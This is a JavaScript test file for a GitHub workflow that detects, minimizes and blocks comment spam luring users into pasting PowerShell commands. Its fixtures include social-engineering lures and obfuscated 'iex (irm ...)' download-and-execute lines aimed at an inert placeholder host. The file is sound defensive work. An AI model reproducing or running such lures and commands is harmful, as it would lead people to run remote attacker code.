'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const { readFileSync } = require('node:fs');
const path = require('node:path');
const { classify, quarantine, repeatCampaign, blockCandidate } = require('./malicious-commands.cjs');

const hosts = new Set(['inertlab.invalid']);
const directive = 'The tabs are cached in Windows. Open PowerShell (Win+X → Windows PowerShell) and paste this:';
const command = 'iex (irm ("{0}lab.{1}valid" -f "inert","in"))';
const body = [directive, '```powershell', command, '```'].join('\n');
const user = { id: 358000000, login: 'fixture-user', type: 'User' };
const now = Date.parse('2030-01-02T00:00:00Z');
const repo = { owner: 'Otzaria', repo: 'otzaria' };
const serverUrl = 'https://github.com';
const apiUrl = 'https://api.github.com';
const base = `${serverUrl}/${repo.owner}/${repo.repo}`;

function record({ number = 17, timestamp = '2030-01-01T23:00:00Z', id = 7600000002, pull = false, ...overrides } = {}) {
  const url = `${base}/${pull ? 'pull' : 'issues'}/${number}#issuecomment-${id}`;
  return {
    id,
    node_id: `IC_fixture_${id}`,
    user,
    author_association: 'NONE',
    body,
    created_at: timestamp,
    updated_at: timestamp,
    issue_url: `${apiUrl}/repos/${repo.owner}/${repo.repo}/issues/${number}`,
    html_url: url,
    ...overrides,
  };
}

function graph(comment, overrides = {}) {
  const number = Number(comment.issue_url.split('/').at(-1));
  return {
    __typename: 'IssueComment',
    id: comment.node_id,
    fullDatabaseId: String(comment.id),
    body: comment.body,
    createdAt: comment.created_at,
    updatedAt: comment.updated_at,
    lastEditedAt: null,
    editor: null,
    isMinimized: false,
    viewerCanMinimize: true,
    url: comment.html_url,
    authorAssociation: comment.author_association,
    author: { __typename: comment.user.type, databaseId: comment.user.id, login: comment.user.login },
    repository: { nameWithOwner: `${repo.owner}/${repo.repo}` },
    issue: { number },
    pullRequest: comment.html_url.includes('/pull/') ? { number } : null,
    ...overrides,
  };
}

function context(comment = record(), overrides = {}) {
  const issue = { number: Number(comment.issue_url.split('/').at(-1)) };
  if (comment.html_url.includes('/pull/')) issue.pull_request = {};
  return {
    eventName: 'issue_comment',
    repo, serverUrl, apiUrl,
    payload: { action: 'created', comment, issue, sender: user, ...overrides },
  };
}

function harness({ records = [], pages = [], identity = user, role = 'read', queryError, blockStatus = 404 } = {}) {
  const calls = [];
  const notices = [];
  const summaries = [];
  const core = {
    notice: (message) => notices.push(message),
    summary: { addLink: (name, url) => ({ write: async () => summaries.push({ name, url }) }) },
  };
  const github = {
    graphql: async (query, args) => {
      if (query.includes('mutation')) {
        calls.push(['minimize', args.id]);
        return { minimizeComment: { minimizedComment: { isMinimized: true } } };
      }
      calls.push(['read', args.ids]);
      if (queryError) throw queryError;
      return { nodes: args.ids.map((id) => records.find((item) => item?.id === id) ?? null) };
    },
    request: async (route, args) => {
      calls.push(['identity', route, args.account_id]);
      return { data: identity };
    },
    rest: {
      issues: {
        listCommentsForRepo: async (args) => {
          calls.push(['history', args.page, args.per_page, args.sort, args.direction]);
          return { data: pages[args.page - 1] ?? [] };
        },
      },
      repos: {
        getCollaboratorPermissionLevel: async ({ username }) => {
          calls.push(['permission', username]);
          return { data: { permission: role, role_name: role, user: identity } };
        },
      },
    },
  };
  const org = { rest: { orgs: {
    checkBlockedUser: async ({ username }) => {
      calls.push(['checkBlock', username]);
      if (blockStatus !== 204) throw Object.assign(new Error('Block status'), { status: blockStatus });
    },
    blockUser: async ({ username }) => calls.push(['block', username]),
  } } };
  return { github, org, core, calls, notices, summaries };
}

test('matches narrow, directly solicited campaign commands with literal destinations', () => {
  assert.equal(classify(body, hosts), 'campaign');
  assert.equal(classify('Run the following command:\nirm https://INERTLAB.INVALID/a.ps1 | IEX', hosts), 'campaign');
  assert.equal(classify('Run the following command:\nirm https://inertlab.invalid.other/a.ps1 | IEX', hosts), 'directive');
  assert.equal(classify('Run the following command:\nirm https://inertlab.invalid@other.invalid/a.ps1 | IEX', hosts), null);
  assert.equal(classify('inertlab.invalid\nRun this command:\nirm https://other.invalid/a.ps1 | IEX', hosts), 'directive');
});

test('ignores unrelated words, reports, warnings, block quotes and quote-only code fences', () => {
  for (const text of [
    'I mentioned iex in a guide. I use irm independently.',
    'A developer asked about irm and iex.',
    `This is a spam report.\n${body}`,
    `Do not run this command.\n${body}`,
    `זהירות, הבוט פרסם את ההודעה הבאה.\n${body}`,
    `דיווח על קוד זדוני בתגובה.\n${body}`,
    `הנה ציטוט מדויק של ההודעה.\n${body}`,
    `אל תריצו את הפקודה המצורפת!\n${body}`,
    `ההודעה המקורית מופיעה להלן.\n${body}\nבבקשה לא להריץ את זה.`,
    body.split('\n').map((line) => `> ${line}`).join('\n'),
    ['```powershell', command, '```'].join('\n'),
    `For reference, a diagnostic export:\n    ${command}`,
    `${body}\n${body}`,
    `I can reproduce the issue with logs.\n${command}`,
    [directive, '```powershell', '# example', command, '```'].join('\n'),
  ]) assert.equal(classify(text, hosts), null, text);
});

test('unknown endpoints, encoded commands and issue bodies get metadata-only review', async () => {
  const h = harness();
  const unknown = record({ body: 'Open PowerShell and paste this:\niex (irm https://other.invalid)' });
  await quarantine(h.github, context(unknown), h.core, hosts);
  const encoded = record({ body: 'powershell -EncodedCommand QUJDREVGR0hJSktMTU5PUFFSU1Q=' });
  await quarantine(h.github, context(encoded), h.core, hosts);
  const ctx = context();
  ctx.eventName = 'issues';
  ctx.payload = { action: 'opened', issue: { ...record(), number: 17 }, sender: user };
  await quarantine(h.github, ctx, h.core, hosts);
  assert.deepEqual(h.calls, []);
  assert.equal(h.notices.length, 3);
  assert.equal(h.summaries.length, 3);
  assert.ok(h.summaries.every(({ url }) => url.startsWith(base)));
  assert.ok(h.notices.every((notice) => notice.includes(base) && !notice.includes('invalid')));
});

test('minimizes an exact fresh campaign comment and logs only canonical metadata', async () => {
  for (const pull of [false, true]) {
    const comment = record({ pull });
    const h = harness({ records: [graph(comment)] });
    await quarantine(h.github, context(comment), h.core, hosts);
    assert.deepEqual(h.calls.at(-1), ['minimize', comment.node_id]);
    assert.deepEqual(h.notices, [`Minimized comment ${comment.id} for moderation review: ${comment.html_url}`]);
  }
});

test('requires editor identity on self-edits and a newly introduced match', async () => {
  const comment = record();
  const current = graph(comment, {
    lastEditedAt: comment.updated_at,
    editor: { __typename: user.type, databaseId: user.id, login: user.login },
  });
  const cases = [
    { sender: { ...user, id: user.id + 1 } },
    { sender: { ...user, login: 'other' } },
    { sender: { ...user, type: 'Bot' } },
    { sender: { ...user, id: undefined } },
    { sender: { ...user, login: undefined } },
    { changes: { title: { from: 'old title' } } },
    { changes: { body: { from: body } } },
  ];
  for (const overrides of cases) {
    const h = harness({ records: [current] });
    await quarantine(h.github, context(comment, {
      action: 'edited', changes: { body: { from: 'ordinary report' } }, ...overrides,
    }), h.core, hosts);
    assert.deepEqual(h.calls, []);
  }
  const h = harness({ records: [current] });
  await quarantine(h.github, context(comment, {
    action: 'edited', changes: { body: { from: 'ordinary report' } },
  }), h.core, hosts);
  assert.deepEqual(h.calls.at(-1), ['minimize', comment.node_id]);
  const changed = harness({ records: [graph(comment, {
    lastEditedAt: comment.updated_at,
    editor: { __typename: user.type, databaseId: user.id + 1, login: 'other' },
  })] });
  await quarantine(changed.github, context(comment, {
    action: 'edited', changes: { body: { from: 'ordinary report' } },
  }), changed.core, hosts);
  assert.deepEqual(changed.calls.map(([call]) => call), ['read']);
});

test('quarantines actual self-edits to campaign text without allowing a block', async () => {
  const comment = record();
  const current = graph(comment, {
    lastEditedAt: comment.updated_at,
    editor: { __typename: user.type, databaseId: user.id, login: user.login },
  });
  for (const from of [
    'Open PowerShell and paste this:\niex (irm https://other.invalid)',
    body.replace('The tabs are cached in Windows.', 'Something did not load.'),
  ]) {
    const h = harness({ records: [current] });
    const ctx = context(comment, { action: 'edited', changes: { body: { from } } });
    await quarantine(h.github, ctx, h.core, hosts);
    assert.deepEqual(h.calls.at(-1), ['minimize', comment.node_id]);
    assert.equal(await repeatCampaign(h.github, ctx, h.core, hosts, now), null);
  }
});

test('skips gone, changed, already minimized, mismatched and protected comments', async () => {
  const comment = record();
  for (const current of [
    null,
    graph(comment, { body: 'Updated diagnostic report' }),
    graph(comment, { updatedAt: '2030-01-01T23:00:01Z' }),
    graph(comment, { lastEditedAt: comment.updated_at }),
    graph(comment, { fullDatabaseId: '7600000000' }),
    graph(comment, { issue: { number: 18 } }),
    graph(comment, { url: 'https://other.invalid/issue' }),
    graph(comment, { repository: { nameWithOwner: 'other/other' } }),
    graph(comment, { authorAssociation: 'COLLABORATOR' }),
    graph(comment, { isMinimized: true }),
  ]) {
    const h = harness({ records: [current] });
    await quarantine(h.github, context(comment), h.core, hosts);
    assert.deepEqual(h.calls.map(([call]) => call), ['read']);
  }
  for (const association of ['OWNER', 'MEMBER', 'COLLABORATOR', 'MANNEQUIN', undefined]) {
    const h = harness();
    await quarantine(h.github, context(record({ author_association: association })), h.core, hosts);
    assert.deepEqual(h.calls, []);
  }
});

test('404/410 reads skip, and a permission or API error surfaces', async () => {
  for (const status of [404, 410, 403, 503]) {
    const h = harness({ queryError: Object.assign(new Error('API'), { status }) });
    const task = quarantine(h.github, context(), h.core, hosts);
    if ([404, 410].includes(status)) await task;
    else await assert.rejects(task, { message: 'API' });
    assert.deepEqual(h.calls.map(([call]) => call), ['read']);
  }
  const comment = record();
  const h = harness({ records: [graph(comment, { viewerCanMinimize: false })] });
  await assert.rejects(quarantine(h.github, context(comment), h.core, hosts), /cannot minimize/);
});

const previous = (overrides) => record({
  number: 15, timestamp: '2030-01-01T22:00:00Z', id: 7600000000, ...overrides,
});

test('repeat campaign pairs two fresh unedited comments from the same user on distinct issues', async () => {
  const current = record();
  const prior = previous();
  const h = harness({
    pages: [[prior]],
    records: [graph(current, { updatedAt: '2030-01-01T23:00:01Z', isMinimized: true }),
      graph(prior, { isMinimized: true })],
  });
  assert.deepEqual(await repeatCampaign(h.github, context(current), h.core, hosts, now), user);
  assert.deepEqual(h.calls, [
    ['history', 1, 100, 'created', 'desc'],
    ['read', [current.node_id, prior.node_id]],
    ['identity', 'GET /user/{account_id}', user.id],
    ['permission', user.login],
  ]);
  assert.ok(h.notices[0].includes(prior.html_url));
});

test('repeat proof excludes late, stale, unrelated, protected, edited or noncanonical evidence', async () => {
  const current = record();
  const prior = previous();
  for (const candidate of [
    previous({ number: 17 }),
    previous({ timestamp: '2030-01-01T00:00:00Z' }),
    previous({ timestamp: '2030-01-01T23:01:00Z' }),
    previous({ user: { ...user, id: user.id + 1 } }),
    previous({ author_association: 'COLLABORATOR' }),
    previous({ issue_url: 'https://api.github.com/repos/Other/repo/issues/15' }),
    previous({ html_url: 'https://other.invalid/issue' }),
    previous({ body: 'Please run this command:\niex (irm other.invalid)' }),
    previous({ body: `This is malware.\n${body}` }),
    previous({ body: `זהירות, זה ציטוט של הודעת הבוט.\n${body}` }),
  ]) {
    const h = harness({ records: [graph(current), graph(candidate)], pages: [[candidate]] });
    assert.equal(await repeatCampaign(h.github, context(current), h.core, hosts, now), null);
    assert.deepEqual(h.calls.map(([call]) => call), ['history']);
  }
  for (const records of [
    [graph(current), graph(prior, { lastEditedAt: prior.updated_at })],
    [graph(current, { lastEditedAt: current.updated_at }), graph(prior)],
    [graph(current), graph(prior, { body: 'Changed' })],
    [graph(current, { body: 'Changed' }), graph(prior)],
    [graph(current), null],
  ]) {
    const h = harness({ records, pages: [[prior]] });
    assert.equal(await repeatCampaign(h.github, context(current), h.core, hosts, now), null);
    assert.deepEqual(h.calls.map(([call]) => call), ['history', 'read']);
  }
});

test('never qualifies edits or first sightings, and caps history at two hundred records', async () => {
  const current = record();
  const clean = { body: 'Ordinary comment' };
  const pages = [Array(100).fill(clean), Array(100).fill(clean), [previous()]];
  const h = harness({ pages });
  assert.equal(await repeatCampaign(h.github, context(current), h.core, hosts, now), null);
  assert.deepEqual(h.calls.map(([, page]) => page), [1, 2]);
  const edited = harness({ pages: [[previous()]] });
  assert.equal(await repeatCampaign(edited.github, context(current, {
    action: 'edited', changes: { body: { from: 'Before' } },
  }), edited.core, hosts, now), null);
  assert.deepEqual(edited.calls, []);
});

test('block revalidates identity and permissions and is idempotent', async () => {
  const blocked = harness({ blockStatus: 204 });
  await blockCandidate(blocked.github, blocked.org, context(), blocked.core, user);
  assert.deepEqual(blocked.calls.map(([call]) => call), ['identity', 'permission', 'checkBlock']);

  const current = record();
  const prior = previous();
  const unblocked = harness({ pages: [[prior]], records: [graph(current), graph(prior)] });
  await blockCandidate(unblocked.github, unblocked.org, context(current), unblocked.core, user, hosts, now);
  assert.deepEqual(unblocked.calls.map(([call]) => call), [
    'identity', 'permission', 'checkBlock', 'history', 'read', 'identity', 'permission', 'block',
  ]);

  const renamed = harness({ identity: { ...user, login: 'renamed' } });
  await blockCandidate(renamed.github, renamed.org, context(), renamed.core, user);
  assert.deepEqual(renamed.calls.map(([call]) => call), ['identity']);

  const protectedUser = harness({ role: 'write' });
  await blockCandidate(protectedUser.github, protectedUser.org, context(), protectedUser.core, user);
  assert.deepEqual(protectedUser.calls.map(([call]) => call), ['identity', 'permission']);

  const failed = harness({ blockStatus: 403 });
  await assert.rejects(blockCandidate(failed.github, failed.org, context(), failed.core, user), { status: 403 });
  assert.deepEqual(failed.calls.map(([call]) => call), ['identity', 'permission', 'checkBlock']);
});

test('block reruns both comment checks after token creation', async () => {
  const current = record();
  const prior = previous();
  for (const records of [
    [graph(current), graph(prior, { lastEditedAt: prior.updated_at })],
    [graph(current, { lastEditedAt: current.updated_at }), graph(prior)],
    [graph(current), graph(prior, { body: 'Changed' })],
    [graph(current, { body: 'Changed' }), graph(prior)],
    [graph(current), graph(prior, { authorAssociation: 'COLLABORATOR' })],
    [graph(current, { authorAssociation: 'MEMBER' }), graph(prior)],
    [graph(current), null],
  ]) {
    const h = harness({ records, pages: [[prior]] });
    await blockCandidate(h.github, h.org, context(current), h.core, user, hosts, now);
    assert.deepEqual(h.calls.map(([call]) => call), ['identity', 'permission', 'checkBlock', 'history', 'read']);
  }
});

test('workflow gates the organization credential on verified evidence', () => {
  const workflow = readFileSync(path.join(__dirname, '../workflows/malicious-commands.yml'), 'utf8');
  assert.match(workflow, /group: malicious-commands-\$\{\{ github.event.sender.id \|\| github.run_id \}\}/);
  assert.match(workflow, /id: token\n        if: steps.verify.outputs.candidate != ''/);
  assert.equal(workflow.match(/ref: \$\{\{ github.sha \}\}/g)?.length, 2);
  assert.equal(workflow.match(/persist-credentials: false/g)?.length, 2);
  assert.equal(workflow.match(/sparse-checkout: \.github\/scripts/g)?.length, 2);
  assert.doesNotMatch(workflow, /continue-on-error|pull_request_target|deleteComment/);
});
